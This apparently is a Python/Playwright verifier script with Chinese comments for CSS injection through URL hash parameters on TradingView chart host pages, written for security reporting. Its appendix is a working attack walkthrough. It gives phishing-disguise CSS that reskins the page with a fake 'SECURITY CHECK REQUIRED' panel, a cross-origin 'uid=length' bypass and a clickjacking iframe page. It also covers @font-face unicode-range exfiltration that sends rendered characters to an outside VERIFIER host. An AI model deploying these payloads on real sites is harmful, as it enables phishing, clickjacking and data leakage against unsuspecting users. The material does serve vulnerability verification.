#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
TradingView chart 宿主页 hash 参数 CSS 注入验证器
前提: 目标存在 /static/chart_main/static/tv-chart.<hash>.html 这类独立图表宿主页,
      内联脚本含 urlParams.customCSS -> addCustomCSSFile() 与 loading_screen -> element.style 拼接。
用法:
  python tv_chart_hash_css_inject.py --url https://TARGET/...tv-chart.<hash>.html --mode data
  python tv_chart_hash_css_inject.py --url ... --mode remote   --css https://cdn.../bootstrap.min.css
  python tv_chart_hash_css_inject.py --url ... --mode loading
  python tv_chart_hash_css_inject.py --url ... --mode control --css http://127.0.0.1:18082/evil.css
依赖: pip install playwright && playwright install chromium
注意: 走代理会污染结论, 建议 --no-proxy-server; DNS 不稳时用 --host-resolver-rules 固定 IP。
"""
import argparse, json, urllib.parse, sys

PAYLOAD_CSS = ('body::before{content:"CSSINJECT";position:fixed;top:0;left:0;'
               'z-index:999999;color:rgb(255,0,0)}')

def build_url(base, mode, css):
    if mode == "data":
        return base + '#uid=zz&customCSS=data:text/css,' + urllib.parse.quote(PAYLOAD_CSS, safe='')
    if mode in ("remote", "control"):
        return base + '#uid=zz&customCSS=' + urllib.parse.quote(css, safe=':/?=&.')
    if mode == "loading":
        obj = {"backgroundColor": 'rgb(1, 2, 3);background-image:url(https://example.org/x.png)'}
        return base + '#uid=zz&loading_screen=' + urllib.parse.quote(json.dumps(obj), safe='')
    raise SystemExit("unknown mode")

PROBE = r"""() => {
  const links = [].map.call(document.querySelectorAll('link'), x => ({h: x.getAttribute('href'), sheet: !!x.sheet}));
  let sheets = [];
  for (let i = 0; i < document.styleSheets.length; i++) {
    try { sheets.push((document.styleSheets[i].href || 'inline').slice(0, 120)); } catch (e) { sheets.push('<blocked>'); }
  }
  const before = getComputedStyle(document.body, '::before');
  const li = document.getElementById('loading-indicator');
  return {
    links: links,
    sheets: sheets,
    bodyBefore: {content: before.content, color: before.color, background: getComputedStyle(document.body).backgroundColor},
    loadingIndicator: li ? {styleAttr: li.getAttribute('style'), bgImg: getComputedStyle(li).backgroundImage} : null,
    title: document.title
  };
}"""

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", required=True, help="tv-chart.html 的完整基础 URL（不含 hash）")
    ap.add_argument("--mode", default="data", choices=["data", "remote", "loading", "control"])
    ap.add_argument("--css", default="https://cdn.jsdelivr.net/npm/bootstrap@5.3.3/dist/css/bootstrap.min.css")
    ap.add_argument("--chrome", default="/usr/local/bin/chromium")
    ap.add_argument("--host-resolver", default="", help="例如 MAP host 1.2.3.4（DNS 不稳时用）")
    a = ap.parse_args()

    from playwright.sync_api import sync_playwright
    url = build_url(a.url.rstrip('#'), a.mode, a.css)
    print("URL:", url[:300], flush=True)

    args = ["--no-sandbox", "--disable-dev-shm-usage", "--no-proxy-server"]
    if a.host_resolver:
        args.append("--host-resolver-rules=" + a.host_resolver)

    with sync_playwright() as p:
        br = p.chromium.launch(executable_path=a.chrome, args=args)
        pg = br.new_context().new_page()
        pg.on("console", lambda m: print("CONSOLE", m.type, m.text[:160], flush=True))
        pg.goto(url, wait_until="load", timeout=45000)
        pg.wait_for_timeout(3500)
        r = pg.evaluate(PROBE)
        print(json.dumps(r, ensure_ascii=False, indent=2), flush=True)

        ok = False
        if a.mode == "data":
            ok = any((l["h"] or "").startswith("data:text/css") for l in r["links"]) and 'CSSINJECT' in r["bodyBefore"]["content"]
        elif a.mode == "remote":
            ok = any(a.css.split("?")[0] in (s or "") for s in r["sheets"])
        elif a.mode == "loading":
            ok = bool(r["loadingIndicator"]) and "background-image" in (r["loadingIndicator"]["styleAttr"] or "")
        elif a.mode == "control":
            # 阴性对照：link.sheet=true 但 background 仍是默认值 / 服务端无请求 == mixed-content 拦截
            ok = not any("background-image" in (l["h"] or "") for l in r["links"])
        print("[RESULT]", a.mode, "VERIFIED" if ok else "NOT-VERIFIED", flush=True)
        br.close()
        sys.exit(0 if ok else 2)

if __name__ == "__main__":
    main()

# =============================================================================
# 附录 A（2026-11-10 真实 Chrome 157 实测）：跨源 iframe 伪装 + 点击劫持
# 这是本类页面真正值钱的部分 —— 只做顶层直链只能证明"能改样式"，
# 加上下面四步才能证明"真实目标域上可以伪装界面并拿到点击回执"。
# =============================================================================
#
# [0] 零凭据判据（1 个请求，先跑这个）
#   curl -sk "https://TARGET/static/chart_main/static/tv-chart.<hash>.html" -D - \
#     | grep -iE 'HTTP/|x-frame-options|content-security-policy|access-control-allow-origin'
#   实测结果：HTTP/2 200、3685B；无 x-frame-options、无 content-security-policy；
#             access-control-allow-origin: *  → 任意源可 iframe 嵌入。
#
# [1] 顶层伪装（诱导受害者直接打开链接）
#   https://TARGET/static/chart_main/static/tv-chart.<hash>.html
#     #localserver=1&symbol=BTC%2FUSDT&interval=5&uid=length&locale=en
#     &customCSS=https%3A%2F%2FVERIFIER%2Fdisguise2.css
#   disguise2.css 用伪元素作画即可整页换皮（不需要 JS）：
#     html::before{content:"";position:fixed;inset:0;z-index:999998;
#                  background:url(https://VERIFIER/panel.svg) center/cover no-repeat}
#     body::before{content:"BIKINGS";position:fixed;top:12%;left:50%;transform:translateX(-50%);
#                  z-index:999999;color:#ffd666;font:700 28px/1.2 sans-serif}
#     body::after{content:"SECURITY CHECK REQUIRED";position:fixed;top:22%;...;color:#ff7875}
#   判据：VERIFIER 日志 GET /disguise2.css（Referer: https://TARGET/）、GET /panel.svg；
#         getComputedStyle(document.body,'::before').content == '"BIKINGS"'；
#         document.body.innerText == ''（原业务文案全被盖住，可见内容 100% 来自注入 CSS）。
#
# [2] 跨源 uid 绕过（决定能不能做点击劫持，最容易踩的坑）
#   普通 uid（uid=zz）在跨源 iframe 内解析 window 引用时抛：
#     SecurityError: Blocked a frame with origin "https://TARGET" from accessing a cross-origin frame
#   → customCSS 一次请求都不发。改成跨源可读的窗口属性名即可：uid=length 实测生效。
#   同族候选：length / parent / top / self / window / closed / opener / frames / name。
#   location、document 等跨源不可读，别用。判据：无 SecurityError + VERIFIER 收到 CSS 请求。
#
# [3] 点击劫持页（VERIFIER 域，实测 127.0.0.1:28082）
#   <iframe src="https://TARGET/static/chart_main/static/tv-chart.<hash>.html
#                 #localserver=1&symbol=BTC%2FUSDT&interval=5&uid=length
#                 &customCSS=https%3A%2F%2FVERIFIER%2Fdisguise2.css"
#           style="width:100%;height:100%;border:0"></iframe>
#   <a id="claim" href="https://VERIFIER/clickjack_hit?panel=account-verify"
#      style="position:absolute;left:38%;top:62%;width:220px;height:52px;opacity:0">x</a>
#   判据：真实点击后 VERIFIER 日志 GET /clickjack_hit?panel=account-verify
#         Referer: http://VERIFIER/（是验证者页而不是目标源）+ 截图里 iframe 区域已是伪造面板。
#   像素量化（可选，写报告有说服力）：面板 #121a2e 184,058px、按钮橙 #ffb800 26,936px。
#
# [4] CSS 外带通道（仅当页面真有可渲染文本，例如父页传入 datafeed 让图表标题/数值渲染）
#   a) @import 链：外层 CSS 内 @import url(//VERIFIER/imp2.css) —— 证明层叠链可串
#   b) 逐元素背景：.tv-chart-title{background-image:url(//VERIFIER/bg-title-hit)}
#   c) @font-face + unicode-range（最实用）：
#        @font-face{font-family:x1;src:url(//VERIFIER/va/U0042);unicode-range:U+0042}
#        给要探测的每个字符建一段，页面渲染到该字符就发一次请求。
#        实测：value 元素 8 个字符、标题 17 个字符被逐个带出。
#        限制：只泄漏"出现过哪些字符"，顺序与重复次数不可恢复，不能当读余额用。
#   d) 属性选择器 [title*="BTC"] / [data-symbol] 在本类页面 0 命中
#        （titleAttrHits=0、dataAttrHits=0），别当主通道。
#
# [5] 边界（写报告必须带，防止把影响吹大）
#   - 验证者可达的跨源上下文里 bodyText 为空 → 业务数据外带不成立，
#     成立的只有：界面伪装、点击劫持、字符集探测。
#   - 目标若加了 X-Frame-Options 或 CSP frame-ancestors → 点击劫持整体不成立，退化为直链钓鱼。
#   - 样式表必须 https（自签证书测试加 --ignore-certificate-errors）；
#     http 明文会被 mixed-content 静默拦截，表现为 link.sheet=true 但服务端 0 请求。
#   - 本类注入没有 JS 执行，报告中不要写成 XSS / output encoding validation。
